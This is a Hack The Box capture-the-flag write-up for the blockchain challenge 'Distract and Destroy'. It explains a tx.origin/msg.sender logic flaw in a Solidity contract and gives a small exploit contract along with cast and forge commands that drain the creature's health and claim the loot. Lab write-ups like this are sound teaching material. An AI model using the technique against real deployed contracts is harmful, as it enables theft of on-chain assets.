---
type: challenge
platform: Hack The Box
category: "blockchain"
difficulty: "easy"
status: Documents
date_started: 2026-01-28
date_completed: 2026-01-28
tags:
  - htb
  - challenge
---

# Distract and Destroy

## Overview

**Category:** blockchain
**Difficulty:** easy
**Platform:** Hack The Box
**Date:** 2026-01-28

> [!note] Challenge Scenario
> We are given a smart contract of a creature with 1000 health points. Our task is to reduce its health to zero and claim the "loot", which marks the challenge as solved.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

The challenge presents two main contracts: `Setup.sol` and `Creature.sol`.

### Creature.sol

The contract contains the following key elements:

- `lifePoints`: initial value of 1000.
- `aggro`: the address that first attacked the creature.
- `attack(uint256 _damage)`: function to deal damage.
- `_isOffBalance()`: helper function that checks the condition `tx.origin != msg.sender`.

```solidity
function attack(uint256 _damage) external {
    if (aggro == address(0)) {
        aggro = msg.sender;
    }

    if (_isOffBalance() && aggro != msg.sender) {
        lifePoints -= _damage;
    } else {
        lifePoints -= 0;
    }
}
```

Conditions for dealing damage:

1. `_isOffBalance()` must be true, meaning `tx.origin != msg.sender`. This occurs when the contract is called by another contract, not directly by a user.
2. `aggro != msg.sender`: the current caller (`msg.sender`) must not be the one holding "aggro".

The vulnerability lies in the `aggro` check logic and the use of `tx.origin`.

- `tx.origin` is the wallet address that initiated the transaction.
- `msg.sender` is the address of the immediate call sender.

If we call `attack` through an intermediary exploit contract, then `msg.sender` will be the exploit's address, while `tx.origin` will be our wallet. This satisfies the `_isOffBalance()` condition.

However, if we simply call the exploit first, it will become the `aggro`, and the condition `aggro != msg.sender` (where both are the exploit's address) will not be satisfied.

## Exploitation

### Strategy

1. Call `attack(0)` directly from our wallet. This sets `aggro` to our wallet address.
2. Call `attack(1000)` through the exploit contract.
   - `msg.sender` will be the contract's address.
   - `tx.origin` will be our wallet.
   - `aggro` is already set to our wallet.
   - Therefore: `tx.origin != msg.sender` (Wallet != Contract) and `aggro != msg.sender` (Wallet != Contract).
3. Call `loot()` to complete the challenge.

### Exploit Code (Exploit.sol)

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface ICreature {
    function attack(uint256 _damage) external;
    function loot() external;
}

contract Exploit {
    function kill(address _target) external {
        ICreature(_target).attack(1000);
    }
}
```

### Execution Steps Using cast

1. **Set aggro to your wallet:**

```bash
cast send $TARGET "attack(uint256)" 0 --rpc-url $RPC --private-key $PRIV_KEY
```

2. **Deploy the exploit:**

```bash
forge create src/Exploit.sol:Exploit --rpc-url $RPC --private-key $PRIV_KEY
```

3. **Attack through the exploit:**

```bash
cast send $EXPLOIT "kill(address)" $TARGET --rpc-url $RPC --private-key $PRIV_KEY
```

4. **Get the flag:**

```bash
cast send $TARGET "loot()" --rpc-url $RPC --private-key $PRIV_KEY
```

> [!info] Tools Used
>
> - `cast`
> - `foundry`
> - `solidity`

## Flag

`HTB{...}`
